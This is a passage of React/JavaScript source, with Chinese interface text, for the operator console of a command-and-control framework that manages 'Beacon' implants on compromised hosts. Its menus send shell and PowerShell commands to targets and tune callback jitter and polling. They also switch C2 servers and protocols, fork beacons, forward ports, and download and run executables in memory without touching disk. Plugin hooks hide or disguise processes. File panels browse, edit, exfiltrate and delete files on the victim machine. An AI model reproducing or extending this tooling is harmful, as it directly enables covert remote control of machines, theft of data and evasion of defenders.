      { label: beacon.platform === 'windows' ? 'CMD 命令执行（Windows）' : 'Bash 命令', command: 'exec', description: beacon.platform === 'windows' ? '通过 cmd.exe /d /s /c 执行命令；保留反斜杠与 URL，不支持 PowerShell。' : '在目标主机通过 /bin/bash -lc 执行系统命令。', params: [
        { key: 'command', label: beacon.platform === 'windows' ? 'CMD 命令' : 'Shell 命令', hint: beacon.platform === 'windows' ? '例如 whoami、dir C:\\Windows、curl http://example.com；支持管道和重定向。' : '原样传递给目标系统 shell，例如 id 或 whoami。', default: beacon.platform === 'windows' ? 'whoami' : 'id' },
      ], build: v => {
        const command = String(v.command || (beacon.platform === 'windows' ? 'whoami' : 'id'))
        return `exec ${command}`
      } },
      ...(beacon.platform === 'windows' ? [{ label: 'PowerShell 命令执行（Windows）', command: 'powershell', description: '通过 PowerShell 执行命令；保留反斜杠与 URL，支持 PowerShell 语法。', params: [
        { key: 'command', label: 'PowerShell 命令', hint: '例如 Get-Process、Get-ChildItem C:\\Windows、Invoke-WebRequest http://example.com。', default: 'Get-Process' },
      ], build: v => {
        const command = String(v.command || 'Get-Process')
        return `powershell ${command}`
      } }] : []),
      { label: '磁盘使用', command: 'df', description: '查看磁盘空间使用情况。', params: [
        { key: 'path', label: '磁盘路径', hint: '要查询的挂载点或路径。', default: '/' },
      ], build: v => `df ${shellQuote(v.path || '/')}` },
      { label: '内存信息', command: 'free', description: '查看系统内存使用情况。', params: [] },
      { label: '当前目录', command: 'pwd', description: '显示 Beacon 当前工作目录。', params: [] },
      { label: '运行中任务', command: 'tasks', description: '查看当前 Beacon 正在执行的任务列表。', params: [] },
      { label: '终止运行任务', command: 'killtask', description: '强制终止指定的正在运行任务。', params: [
        { key: 'task_id', label: '任务 ID', hint: '从“运行中任务”结果中复制的 task_... ID。', default: '' },
      ], build: v => `killtask ${shellQuote(v.task_id || '')}` },
      { label: '回连参数设置', command: 'settings', description: '按需修改快端、慢端、当前间隔、抖动、聚合和并发；留空的参数保持原值。', params: [
        { key: 'min', label: '快端 --min (s)', hint: '最短轮询间隔，例如 3。', default: '', type: 'number' },
        { key: 'max', label: '慢端 --max (s)', hint: '空闲时最长轮询间隔，例如 30。', default: '', type: 'number' },
        { key: 'current', label: '当前 --current (s)', hint: '立即生效的当前轮询间隔。', default: '', type: 'number' },
        { key: 'jitter', label: '抖动 --jitter', hint: '0 到 0.9 之间的抖动比例。', default: '', type: 'number' },
        { key: 'finish', label: '聚合 --finish (s)', hint: '结果聚合等待时间。', default: '', type: 'number' },
        { key: 'concurrency', label: '并发 --concurrency', hint: '最大并发任务数，1 到 64。', default: '', type: 'number' },
      ], build: v => {
        const parts = ['settings']
        for (const key of ['min', 'max', 'current', 'jitter', 'finish', 'concurrency']) {
          if (String(v[key] ?? '').trim() !== '') parts.push(`--${key} ${Number(v[key])}`)
        }
        return parts.join(' ')
      } },
      { label: '协议升级', command: 'upgrade', description: '切换回连 IP/URL、端口和协议，可附带新 Token 与密钥。', params: [
        { key: 'url', label: 'URL（可选）', hint: '例如 https://new-c2.example.com。填写后优先使用 URL 主机和端口。', default: '' },
        { key: 'host', label: 'IP / 主机（可选）', hint: '没有 URL 时填写目标 IP 或主机名。', default: '' },
        { key: 'port', label: '端口', hint: '新监听器端口。', default: '', type: 'number' },
        { key: 'protocol', label: '协议', hint: 'udp / tcp / http / https / dns。', default: 'tcp' },
        { key: 'token', label: '新 Token（可选）', hint: '目标载荷的 payload_token；不填保持当前值。', default: '' },
        { key: 'key', label: '新密钥（可选）', hint: '32 字节密钥的 Base64；不填保持当前值。', default: '' },
      ], build: v => {
        const parts = ['upgrade']
        if (String(v.url || '').trim()) parts.push(`--url ${shellQuote(v.url)}`)
        else if (String(v.host || '').trim()) parts.push(`--host ${shellQuote(v.host)}`)
        if (String(v.port || '').trim()) parts.push(`--port ${Number(v.port)}`)
        if (String(v.protocol || '').trim()) parts.push(`--protocol ${shellQuote(v.protocol)}`)
        if (String(v.token || '').trim()) parts.push(`--token ${shellQuote(v.token)}`)
        if (String(v.key || '').trim()) parts.push(`--key ${shellQuote(v.key)}`)
        return parts.join(' ')
      } },
      { label: '独立 Fork', command: 'fork', description: '派生一个参数完全相同的独立 Beacon 进程；两个进程互不依赖。', params: [] },
    ] },
    { id: 'portfwd', label: '端口转发', items: [
      { label: '启动 TCP 端口转发', command: 'portfwd', description: '载荷监听本地端口，将所有 TCP 流量转发到指定 IP/域名:端口或 URL:端口。', params: [
        { key: 'portfwdPort', label: '监听端口', hint: '载荷端监听的 TCP 端口。', default: '8888', type: 'number' },
        { key: 'portfwdTarget', label: '目标 IP/域名:端口', hint: '例如 10.0.0.5:80、example.com:8080 或 http://example.com:8080。', default: '127.0.0.1:80', type: 'text' },
      ], build: v => `portfwd ${Number(v.portfwdPort || 8888)} ${shellQuote(v.portfwdTarget || '')}` },
      { label: '查看端口转发', command: 'portfwd list', description: '列出当前载荷上运行的端口转发和流量统计。', params: [] },
      { label: '停止端口转发', command: 'portfwd stop', description: '按 forward_id 停止端口转发。', params: [
        { key: 'portfwdId', label: '转发 ID', hint: '例如 pf_xxxxxxxxxxxx。', default: '', type: 'text' },
      ], build: v => `portfwd stop ${shellQuote(v.portfwdId || '')}` },
    ] },
    { id: 'memexec', label: '内存执行', items: [
      { label: '内存加载执行 EXE / ELF', command: 'memexec', description: '从本地路径读取或从 URL 下载可执行文件到内存，不落盘直接执行。', params: [
        { key: 'memSource', label: '文件路径或下载 URL', hint: '例如 C:/temp/a.exe、/tmp/a.elf 或 http://server/a.exe。', default: '', type: 'text' },
        { key: 'memTimeout', label: '超时秒数', hint: '等待目标程序返回的最长时间。', default: '60', type: 'number' },
      ], build: v => `memexec ${shellQuote(v.memSource || '')}${String(v.memTimeout || '').trim() ? ` --timeout ${Number(v.memTimeout)}` : ''}` },
    ] },
  ]
  const pluginQuickItems = useMemo(() => {
    const items = []
    for (const plugin of plugins || []) {
      if (plugin.kind !== 'implant' || plugin.platform !== beacon.platform) continue
      for (const quick of plugin.quick || []) {
        if (!quick || quick.enabled === false) continue
        const template = String(quick.command_template || '').trim()
        if (!template) continue
        const params = (quick.params || []).map(param => {
          const type = param.type || 'text'
          const defaultQuote = ['number', 'checkbox', 'select'].includes(type) ? 'none' : 'auto'
          return {
            ...param,
            key: param.name,
            label: param.label || param.name,
            type,
            hint: param.hint || param.description || '',
            options: Array.isArray(param.options) ? param.options : [],
            quote: param.quote || defaultQuote,
            default: param.default ?? (type === 'checkbox' ? false : ''),
            default_from: param.default_from || '',
            omit_if_empty: Boolean(param.omit_if_empty),
            prefix: param.prefix || '',
            suffix: param.suffix || '',
            required: Boolean(param.required),
            taskArg: param.task_arg || param.name,
          }
        })
        items.push({
          id: `plugin:${plugin.name}:${quick.module || 'other'}:${quick.label}`,
          module: quick.module || 'other',
          moduleLabel: quick.module_label || quick.module || '其他',
          order: Number(quick.order ?? 100),
          label: quick.label,
          command: template,
          template,
          description: quick.description || '',
          params,
          dynamic: true,
          pluginName: plugin.name,
          pluginCommand: plugin.commands?.[0] || String(plugin.name || '').split('/').pop(),
          pluginDisplayName: plugin.display_name || plugin.name,
          fixedArgs: quick.fixed_args || {},
          platform: beacon.platform,
        })
      }
    }
    items.sort((a, b) => {
      const moduleCompare = String(a.moduleLabel).localeCompare(String(b.moduleLabel), 'zh-CN')
      if (moduleCompare) return moduleCompare
      if (a.order !== b.order) return a.order - b.order
      return String(a.label).localeCompare(String(b.label), 'zh-CN')
    })
    return items
  }, [plugins, beacon.platform])
  const staticQuickItems = quickModules.flatMap(module => module.items.map(item => ({ ...item, moduleLabel: module.label })))
  const dynamicQuickKeys = new Set(pluginQuickItems.flatMap(item => {
    const token = String(item.command || '').trim().split(/\s+/)[0]?.toLowerCase() || ''
    const label = String(item.label || '').toLowerCase()
    return [`${token}|${label}`, `${item.module}|${label}`]
  }))
  const allQuickItems = [
    ...pluginQuickItems,
    ...staticQuickItems.filter(item => {
      const token = String(item.command || '').trim().split(/\s+/)[0]?.toLowerCase() || ''
      return !dynamicQuickKeys.has(`${token}|${String(item.label || '').toLowerCase()}`)
    }),
  ]
  const filteredQuickItems = allQuickItems.filter(item => `${item.label} ${item.command} ${item.description} ${item.pluginDisplayName || ''}`.toLowerCase().includes(quickSearch.trim().toLowerCase()))
  const renderQuickCommand = (item, values) => item.build ? item.build(values) : buildQuickTemplateCommand(item, values, beacon.platform, path)
  const buildQuickTaskArgs = (item, values) => {
    const taskArgs = { ...(item.fixedArgs || {}) }
    for (const param of item.params || []) {
      let value = values[param.key]
      if (param.type === 'checkbox') {
        value = Boolean(value)
      } else {
        let text = String(value ?? '').trim()
        if (['processhide', 'lprocesshide', 'wprocesshide', 'masquerade', 'lmasquerade', 'wmasquerade'].includes(String(item.pluginCommand || '').toLowerCase())) text = unwrapQuotedValue(text)
        if (!text && param.default_from === 'cwd') text = path || '.'
        if (text === '' && param.omit_if_empty) continue
        if (param.type === 'number' && text !== '') {
          const numeric = Number(text)
          value = Number.isFinite(numeric) ? numeric : text
        } else {
          value = text
        }
      }
      taskArgs[param.taskArg || param.name] = value
    }
    return taskArgs
  }
  const dispatchQuickTask = async (item, cmdline, taskArgs) => {
    const entryId = crypto.randomUUID ? `quick-${crypto.randomUUID()}` : `quick-${Date.now()}-${Math.random().toString(16).slice(2)}`
    const entry = { id: entryId, cmd: cmdline, output: '正在创建任务…', status: '' }
    addOutput(entry); setInput(''); setShowSuggest(false)
    try {
      try { await recordHistory(cmdline, 'quick') } catch { /* local history must not block dispatch */ }
      const task = await action('task.create', { beacon_id: beacon.id, plugin: item.pluginCommand, args: taskArgs })
      void trackCommandTask(entryId, task)
    } catch (err) {
      updateOutput(entryId, err.message)
      updateTaskStatus(entryId, '下发失败')
    }
  }
  const openQuick = (item) => {
    const defaults = {}
    for (const param of item.params || []) {
      if (param.type === 'checkbox') {
        defaults[param.key] = Boolean(param.default)
      } else if (param.default_from === 'cwd' && !param.default) {
        defaults[param.key] = path || '.'
      } else {
        defaults[param.key] = param.default ?? ''
      }
    }
    if (!item.params || item.params.length === 0) {
      setQuickDialog(null)
      setTab('terminal')
      const cmdline = renderQuickCommand(item, {})
      if (item.dynamic) {
        void dispatchQuickTask(item, cmdline, buildQuickTaskArgs(item, {}))
      } else {
        setInput(cmdline)
        runCommand(cmdline)
      }
      return
    }
    setQuickDialog(item)
    setQuickValues(defaults)
  }
  const quickCommand = quickDialog ? renderQuickCommand(quickDialog, quickValues) : ''
  const executeQuick = () => {
    if (!quickDialog) return
    const item = quickDialog
    const cmdline = renderQuickCommand(item, quickValues)
    setQuickDialog(null)
    setTab('terminal')
    if (item.dynamic) {
      void dispatchQuickTask(item, cmdline, buildQuickTaskArgs(item, quickValues))
    } else {
      setInput(cmdline)
      runCommand(cmdline)
    }
  }
  const treeRows = useMemo(() => {
    const rows = []
    const walk = (items, depth) => {
      for (const item of items || []) {
        rows.push({ ...item, _depth: depth })
        if (item.kind === 'dir' && expandedDirs[item.path] && fileChildren[item.path]) {
          walk(fileChildren[item.path], depth + 1)
        }
      }
    }
    walk(entries, 0)
    return rows
  }, [entries, fileChildren, expandedDirs])

  const visibleHistory = historyEntries.slice(0, 2000)

  const controlPanel = (<>
    <Panel title="Beacon 信息与回连设置" eyebrow="BEACON CONTROL" className="beacon-info-panel" right={<button className="ghost" onClick={loadBeaconInfo}>刷新信息</button>}>
      <div className="beacon-info-grid">
        <div><span>Beacon ID</span><code>{beaconInfo.id}</code></div>
        <div><span>平台 / 协议</span><strong>{beaconInfo.platform} / {beaconInfo.protocol}</strong></div>
        <div><span>用户</span><strong>{beaconInfo.username || '—'}</strong></div>
        <div><span>回连 IP</span><strong>{beaconInfo.remote_ip || beaconInfo.client_ip || '—'}</strong></div>
        <div><span>Python</span><strong>{beaconInfo.python_version || '—'}</strong></div>
        <div><span>载荷模板</span><strong>{beaconInfo.python_template_name || beaconInfo.python_template_id || '—'}{beaconInfo.python_profile ? ` · ${beaconInfo.python_profile}` : ''}</strong></div>
        <div><span>回连目标</span><strong>{beaconInfo.callback_target || '—'}</strong></div>
        <div><span>当前目录</span><code>{beaconInfo.cwd || '—'}</code></div>
        <div><span>状态</span><strong><Status status={beaconInfo.status} /></strong></div>
        <div><span>移除次数</span><strong>{beaconInfo.reactivation_count || 0}</strong></div>
        <div><span>最近恢复</span><strong>{beaconInfo.last_reactivated_at || '—'}</strong></div>
        <div><span>监听器</span><code>{beaconInfo.listener_id || '—'}</code></div>
        <div><span>载荷</span><code>{beaconInfo.payload_id || '—'}</code></div>
        <div><span>首次上线</span><strong>{beaconInfo.first_seen || '—'}</strong></div>
        <div><span>最后心跳</span><strong>{beaconInfo.last_seen || '—'}</strong></div>
        <div><span>当前心跳间隔</span><strong>{beaconInfo.heartbeat_interval != null ? `${Math.round(beaconInfo.heartbeat_interval)}s` : '—'}</strong></div>
        <div><span>快端 / 慢端</span><strong>{beaconInfo.heartbeat_fast ?? '—'}s / {beaconInfo.heartbeat_slow ?? '—'}s</strong></div>
        <div><span>抖动 / 结果聚合</span><strong>{beaconInfo.heartbeat_jitter ?? '—'} / {beaconInfo.result_finish_delay ?? '—'}s</strong></div>
        <div><span>最大并发任务</span><strong>{beaconInfo.max_concurrent_tasks ?? '—'}</strong></div>
        <div><span>空闲轮数</span><strong>{beaconInfo.heartbeat_idle_rounds ?? 0}</strong></div>
        <div><span>累计下发</span><strong>{beaconInfo.heartbeat_dispatch_total ?? 0}</strong></div>
        <div><span>连续失败</span><strong>{beaconInfo.heartbeat_failures ?? 0}</strong></div>
        <div><span>下次回连</span><strong>{beaconInfo.next_poll_at ? `${Math.max(0, Math.round(beaconInfo.next_poll_at - Date.now() / 1000))}s` : '—'}</strong></div>
      </div>
      <div className="beacon-settings-row">
        <label>快端(s)<input type="number" step="0.5" value={beaconSettings.fast_interval} onChange={e => updateBeaconSetting('fast_interval', e.target.value)} /></label>
        <label>慢端(s)<input type="number" step="1" value={beaconSettings.slow_interval} onChange={e => updateBeaconSetting('slow_interval', e.target.value)} /></label>
        <label>当前(s)<input type="number" step="0.5" value={beaconSettings.current_interval} onChange={e => updateBeaconSetting('current_interval', e.target.value)} /></label>
        <label>抖动<input type="number" step="0.05" min="0" max="0.9" value={beaconSettings.jitter} onChange={e => updateBeaconSetting('jitter', e.target.value)} /></label>
        <label>聚合(s)<input type="number" step="0.5" value={beaconSettings.finish_delay} onChange={e => updateBeaconSetting('finish_delay', e.target.value)} /></label>
        <label>并发<input type="number" step="1" min="1" max="64" value={beaconSettings.max_concurrent_tasks} onChange={e => updateBeaconSetting('max_concurrent_tasks', e.target.value)} /></label>
        <button className="primary" onClick={saveBeaconSettings}>应用 Beacon 设置</button>
      </div>
      {settingsMsg && <div className="hint">{settingsMsg}</div>}
      <div className="beacon-protocol-row protocol-upgrade-form">
        <label>协议<select value={upgradeForm.protocol} onChange={e => setUpgradeForm(prev => ({ ...prev, protocol: e.target.value }))}><option value="udp">UDP</option><option value="tcp">TCP</option><option value="http">HTTP</option><option value="https">HTTPS</option><option value="dns">DNS</option></select></label>
        <label>目标 IP / URL<input value={upgradeForm.target} onChange={e => setUpgradeForm(prev => ({ ...prev, target: e.target.value }))} placeholder="192.0.2.10 或 tcp://host:9001" /></label>
        <label>端口<input type="number" value={upgradeForm.port} onChange={e => setUpgradeForm(prev => ({ ...prev, port: e.target.value }))} placeholder="URL 已带端口可留空" /></label>
        <label>新 Token（可选）<input value={upgradeForm.token} onChange={e => setUpgradeForm(prev => ({ ...prev, token: e.target.value }))} placeholder="留空保持当前 Token" /></label>
        <label>新密钥（可选）<input value={upgradeForm.key} onChange={e => setUpgradeForm(prev => ({ ...prev, key: e.target.value }))} placeholder="Base64 32字节，留空保持当前密钥" /></label>
        <button className="ghost" onClick={upgradeProtocol}>升级协议</button>
        <div className="hint protocol-hint">支持 IP 或 URL；升级会通过 upgrade 插件先在服务端完成密钥握手，再切换回连目标。</div>
        {protocolMsg && <span className="hint protocol-msg">{protocolMsg}</span>}
      </div>
    </Panel>
    <Panel title="Beacon 备注" eyebrow="TARGET NOTES" className="beacon-note-panel">
      <div className="beacon-note-editor">
        <textarea value={beaconNote} onChange={e => { setBeaconNote(e.target.value); setNoteDirty(true) }} placeholder="记录这个 Beacon 是什么主机、什么业务、什么用途、注意事项……" />
        <div className="modal-actions"><span className="hint">{noteDirty ? '有未保存修改' : noteMsg || '备注保存在服务端文件数据库'}</span><button className="primary" onClick={saveBeaconNote}>保存备注</button></div>
      </div>
    </Panel>
    <Panel title="当前排队命令" eyebrow="SERVER EXECUTION QUEUE" className="beacon-queue-panel" right={<div className="quick-buttons"><span className="micro">{taskHistory.filter(task => task.status === 'queued').length} QUEUED</span><button className="ghost danger" onClick={stopQueue} disabled={stopBusy}>急停清空队列</button></div>}>
      <div className="beacon-queue-list">{taskHistory.filter(task => task.status === 'queued').map(task => <div className="beacon-queue-row" key={task.id}><div><strong>{task.display || task.plugin}</strong><small>{task.id} · {task.created_at?.slice(5, 19) || ''}</small></div><pre>{JSON.stringify(task.args || {}, null, 2)}</pre></div>)}{!taskHistory.filter(task => task.status === 'queued').length && <div className="empty">当前没有等待下发的命令</div>}{queueMsg && <div className="hint">{queueMsg}</div>}</div>
    </Panel>
  </>)

  const liveTaskIds = new Set(outputs.map(item => item.taskId).filter(Boolean))
  const serverHistoryEntries = taskHistory.filter(task => !liveTaskIds.has(task.id) && !clearedTaskIds.has(task.id)).map(task => ({
    id: `history-${task.id}`,
    cmd: task.display || task.plugin || task.id,
    output: task.error || task.output || (task.status === 'queued' ? '等待 Beacon 领取任务…' : `任务状态：${task.status}`),
    status: `${task.auto_sequence ? 'AUTO · ' : ''}${String(task.status || 'unknown').toUpperCase()} · ${task.created_at?.slice(5, 16) || ''}`,
    history: true,
  }))
  const terminalEntries = [...serverHistoryEntries, ...outputs]
  const terminalNearBottom = (element, threshold = 32) => !!element && element.scrollHeight - element.scrollTop - element.clientHeight <= threshold
  const onTerminalScroll = (event) => {
    const element = event.currentTarget
    const top = element.scrollTop
    if (top < terminalScrollRef.current.top - 1) terminalScrollRef.current.follow = false
    else if (terminalNearBottom(element)) terminalScrollRef.current.follow = true
    terminalScrollRef.current.top = top
  }
  useLayoutEffect(() => {
    if (tab !== 'terminal') return
    const element = terminalRef.current
    if (!element) return
    if (terminalScrollRef.current.follow) {
      element.scrollTop = element.scrollHeight
      terminalScrollRef.current.top = element.scrollTop
    } else {
      element.scrollTop = terminalScrollRef.current.top
    }
    return () => { if (terminalRef.current) terminalScrollRef.current.top = terminalRef.current.scrollTop }
  }, [tab])
  useEffect(() => {
    if (tab !== 'terminal') return
    const element = terminalRef.current
    if (!element) return
    const followBottom = () => {
      if (!terminalScrollRef.current.follow) return
      requestAnimationFrame(() => {
        if (terminalRef.current && terminalScrollRef.current.follow) {
          terminalRef.current.scrollTop = terminalRef.current.scrollHeight
          terminalScrollRef.current.top = terminalRef.current.scrollTop
        }
      })
    }
    followBottom()
    const observer = new MutationObserver(followBottom)
    observer.observe(element, { childList: true, subtree: true, characterData: true })
    return () => observer.disconnect()
  }, [tab])

  return <div className="page beacon-page">
    <header className="page-head"><div><button className="link" onClick={onBack}>← 返回</button><div className="eyebrow">BEACON WORKSPACE</div><h1>{beacon.hostname}<span>_</span></h1><p>{beacon.id} · {beacon.platform} · 权限 {beaconPrivilegeLabel(beaconPrivilegeLevel(beacon))} · {beacon.protocol} · {beacon.username} · 回连IP {beacon.remote_ip || beacon.client_ip || '—'}</p></div><Status status={beacon.status} /></header>
    {(beacon?.status || beaconInfo.status) !== 'online' && <Banner text="Beacon 当前离线：任务不会立即执行。请等待心跳恢复后再下发，或重新生成载荷上线。" tone="error" />}
    <div className="workspace-tabs"><button className={tab === 'terminal' ? 'active' : ''} onClick={() => setTab('terminal')}>⌘ 命令界面</button><button className={tab === 'files' ? 'active' : ''} onClick={() => setTab('files')}>▤ 文件编辑界面</button><button className={tab === 'control' ? 'active' : ''} onClick={() => setTab('control')}>◈ Beacon 控制</button></div>
    <KeepAlivePane active={tab === 'terminal'} baseClass="beacon-tab-pane">
    <div className="command-workspace">
      <div className="command-main">
        <Panel title="命令终端" eyebrow="EXECUTION" right={<div className="quick-buttons"><span className="micro">{beacon.protocol} · {beacon.platform}</span><button className="ghost" onClick={clearTerminal} title="仅清空当前终端显示，不删除服务端任务历史">清屏</button></div>} className="terminal-panel">
          <LineFilter entries={outputs} filter={filter} setFilter={setFilter} nextFilter={nextFilter} setNextFilter={setNextFilter} />
          <div className="terminal" ref={terminalRef} onScroll={onTerminalScroll}>{terminalEntries.map(entry => <div key={entry.id} className={`terminal-entry ${entry.history ? 'history-entry' : ''}`}><div className="cmdline"><span>{entry.history ? '↺' : 'λ'}</span><code>{entry.cmd}</code></div>{entry.status && <div className="task-status">{entry.status}{isActiveTaskEntry(entry) && <button className="terminal-cancel" onClick={() => cancelTrackedTask(entry)}>取消任务</button>}</div>}<pre>{displayOutput(entry)}</pre></div>)}{parallelTaskCount > 0 && <div className="terminal-entry"><div className="cmdline"><span>◌</span><code>并行任务 {parallelTaskCount} 个执行中…</code></div></div>}</div>
          <div className="cmd-input-wrap">
            {showSuggest && input.trim() && suggestions.length > 0 && <div className="suggestions">{suggestions.map(s => <button key={s} onClick={() => { setInput(/^help\s+/i.test(input.trim()) ? `help ${s} ` : `${s} `); setShowSuggest(false) }}>{s}</button>)}</div>}
            <div className="cmd-input"><span>λ</span><input value={input} title="按 ESC 临时隐藏或恢复补全候选" placeholder="输入命令，如 ls /tmp、ps、exec id；help lls 查看插件说明" onChange={e => { const value = e.target.value; setInput(value); setShowSuggest(value.trim().length > 0); setHistoryIndex(-1) }} onKeyDown={handleCommandInputKeyDown} /><button className="primary" onClick={() => runCommand()}>执行</button><button className="ghost danger" onClick={stopQueue} disabled={stopBusy}>急停</button></div>
            <div className="hint">Tab 补全 · ↑/↓ 本地命令历史 · 支持连续下发并行任务 · 输入 help &lt;插件&gt; 查看中文说明（不下发载荷）· clear 清屏{parallelTaskCount > 0 ? ` · 并行执行中 ${parallelTaskCount}` : ''} · 正则筛选仅影响显示{queueMsg && <span className="queue-stop-msg"> · {queueMsg}</span>}</div>
          </div>
        </Panel>
        <Panel title="Python 脚本下发" eyebrow="LOCAL PYTHON CLIENT" right={<div className="python-panel-actions"><button className="ghost" onClick={savePythonTemplate}>保存为本地模板</button><button className="primary" onClick={sendPython} disabled={pySubmitting || !pyScript.trim()}>{pySubmitting ? '下发中…' : '下发 Python 脚本'}</button></div>} className="python-panel">
          <div className="script-toolbar"><input value={pyName} onChange={e => setPyName(e.target.value)} placeholder="模板名称" /><select value={templateName} onChange={e => { setTemplateName(e.target.value); if (e.target.value) applyTemplate(e.target.value) }}><option value="">选择本地模板</option>{templates.map(item => <option key={item.name} value={item.name}>{item.name}</option>)}</select><button className="ghost" onClick={deleteTemplate} disabled={!templateName}>删除模板</button></div>
          <PythonEditor value={pyScript} onChange={setPyScript} className="python-editor-syntax" height="280px" />
          <div className="python-panel-footer">
            {templateMsg && <div className="hint">{templateMsg}</div>}
            <div className="hint">脚本不落目标磁盘 · 下发后在目标 Beacon 进程内执行，不会写入目标磁盘；本地模板保存在当前浏览器。</div>
          </div>
        </Panel>
      </div>
      <div className="command-side">
        <Panel title="快速操作" eyebrow="ALL COMMANDS" className="quick-panel" right={<span className="micro">{filteredQuickItems.length} CMDS</span>}>
          <div className="quick-search"><input value={quickSearch} onChange={e => setQuickSearch(e.target.value)} placeholder="搜索命令 / 功能，例如：文件、进程、端口、killtask…" /></div>
          <div className="quick-all-list">{filteredQuickItems.map(item => <button key={`${item.moduleLabel}:${item.label}`} className="quick-all-row" onClick={() => openQuick(item)}><span className="quick-category">{item.moduleLabel}</span><strong>{item.label}</strong><code>{item.command}</code></button>)}{!filteredQuickItems.length && <div className="empty">没有匹配的快速操作</div>}</div>
        </Panel>
        <Panel title="命令历史" eyebrow="LOCAL FILE HISTORY" className="history-panel" right={<button className="ghost" onClick={clearHistory}>清空</button>}>
          <div className="history-list">{visibleHistory.map(item => <div className="history-row" key={item.id}><button className="history-select" onClick={() => { setInput(item.command); setTab('terminal') }}><span>{item.ts?.slice(5, 16)}</span><code>{item.command}</code><small>{item.kind}</small></button><button className="history-replay" onClick={() => runCommand(item.command)}>↻ 再次下发</button></div>)}{!visibleHistory.length && <div className="empty">暂无本地历史</div>}</div>
          <div className="hint">最多显示最近 2000 条；超出高度可用滚轮上下滚动查看。历史保存在本地客户端：<code>clients/local_data/history/</code>，每条命令一个 JSON 文件。</div>
        </Panel>
      </div>
    </div>
    </KeepAlivePane>
    <KeepAlivePane active={tab === 'files'} baseClass="beacon-tab-pane">
      <div className="file-edit-workspace">
      <Panel title="文件浏览器" eyebrow="DIRECTORY" className="file-panel" right={<div className="quick-buttons"><button className="ghost" onClick={openCreateFile} disabled={busy}>＋ 新建文件</button><label className="file-upload">上传<input type="file" onChange={e => { const file = e.target.files?.[0]; e.target.value = ''; uploadToTarget(file) }} /></label><button className="ghost" onClick={() => loadDir(path)} disabled={busy}>刷新</button></div>}>
        <div className="path-row"><button className="ghost" onClick={() => loadDir(path === '/' ? '/' : path.split('/').slice(0, -1).join('/') || '/')}>↑</button><input value={path} onChange={e => setPath(e.target.value)} onKeyDown={e => e.key === 'Enter' && loadDir(path)} /><button className="ghost" onClick={() => loadDir(path)}>打开</button></div>
        <div className="file-list-head"><span></span><span>权限</span><span>用户</span><span>用户组</span><span>名称</span><span>大小</span><span>修改时间</span></div>
        <div className="file-list">{treeRows.map(entry => {
          const actionOpen = fileActionEntry?.path === entry.path
          const active = selectedFile?.path === entry.path || actionOpen
          const rowTitle = `完整名称：${entry.name}\n路径：${entry.path || entry.name}\n类型：${entry.kind}\n权限：${entry.mode || '—'}\n用户/组：${entry.owner ?? entry.uid ?? '—'} / ${entry.group ?? entry.gid ?? '—'}\n大小：${entry.kind === 'dir' ? 'DIR' : `${entry.size} B`}\n修改时间：${entry.mtime || '—'}\n点击查看操作`
          const toggleActions = () => setFileActionEntry(prev => prev?.path === entry.path ? null : entry)
          return <React.Fragment key={entry.path || entry.name}>
            <div className={`file-row ${active ? 'active' : ''}`} role="button" tabIndex={0} title={rowTitle} aria-label={`${entry.name} ${entry.path || ''}`} style={{ paddingLeft: `${15 + entry._depth * 20}px` }} onClick={toggleActions} onKeyDown={e => { if (e.key === 'Enter' || e.key === ' ') { e.preventDefault(); toggleActions() } }}>
              <span className="file-expander">{entry.kind === 'dir' ? (expandedDirs[entry.path] ? '▾' : '▸') : '·'}</span>
              <span className="file-mode">{entry.mode || '—'}</span>
              <span className="file-owner">{entry.owner ?? entry.uid ?? '—'}</span>
              <span className="file-group">{entry.group ?? entry.gid ?? '—'}</span>
              <span className="file-name" title={rowTitle}>{entry.name}</span>
              <span className="file-size">{entry.kind === 'dir' ? 'DIR' : `${entry.size} B`}</span>
              <span className="file-time">{entry.mtime?.slice(5, 16) || '—'}</span>
            </div>
            {actionOpen && <div className="file-row-actions" style={{ marginLeft: `${15 + entry._depth * 20}px` }}>
              {entry.kind === 'dir' ? <>
                <button className="ghost" onClick={async () => { setFileActionEntry(null); await toggleDir(entry) }}>{expandedDirs[entry.path] ? '收起' : '展开'}</button>
                <button className="ghost" onClick={() => { setFileActionEntry(null); downloadEntry(entry) }} disabled={busy} title="递归扫描目录：小目录直接打包，大目录压缩，超大压缩包分片传输；浏览器保存为 ZIP">下载</button>
                <button className="ghost danger" onClick={() => { setFileActionEntry(null); openDeleteTarget(entry) }}>删除</button>
              </> : <>
                <button className="ghost" onClick={() => { setFileActionEntry(null); openFile(entry, 'view') }}>查看</button>
                <button className="ghost" onClick={() => { setFileActionEntry(null); openFile(entry, 'edit') }}>编辑</button>
                <button className="ghost" onClick={() => { setFileActionEntry(null); downloadEntry(entry) }} disabled={busy} title="普通文件直接下载，大文件自动分片传输">下载</button>
                <button className="ghost danger" onClick={() => { setFileActionEntry(null); openDeleteTarget(entry) }}>删除</button>
              </>}
            </div>}
          </React.Fragment>
        })}{!treeRows.length && <div className="empty">目录为空或尚未加载</div>}</div>
        {fileMsg && <div className="hint">{fileMsg}</div>}
      </Panel>
      <Panel title={selectedFile ? selectedFile.path : '文件查看 / 编辑'} eyebrow="FILE EDITOR" className="file-editor-panel" right={selectedFile ? <div className="quick-buttons"><button className={fileMode === 'view' ? 'primary' : 'ghost'} onClick={() => setFileMode('view')}>查看</button><button className={fileMode === 'edit' ? 'primary' : 'ghost'} onClick={() => setFileMode('edit')} disabled={selectedFile.binary}>编辑</button></div> : null}>
        {selectedFile ? <>
          <div className="file-meta"><span title={selectedFile.path}>路径：{selectedFile.path}</span><span>{selectedFile.binary ? 'BINARY' : 'TEXT'}</span><span>{selectedFile.text?.length || 0} chars</span>{fileMode === 'edit' && <span className="warn">编辑模式</span>}</div>
          {fileMode === 'edit' ? <textarea className="file-editor" value={fileEdit} onChange={e => setFileEdit(e.target.value)} spellCheck={false} /> : <pre className="file-viewer">{selectedFile.binary ? `[binary]\n${(selectedFile.content_b64 || '').slice(0, 4000)}` : selectedFile.text}</pre>}
          {fileMode === 'edit' && <div className="modal-actions"><button className="ghost" onClick={() => { setFileEdit(selectedFile.text); setFileMode('view') }}>取消</button><button className="primary" onClick={saveSelectedFile} disabled={busy}>保存到目标</button></div>}
        </> : <div className="empty">在左侧选择文件查看或编辑。</div>}
        {fileMsg && <div className="hint">{fileMsg}</div>}
      </Panel>
      </div>
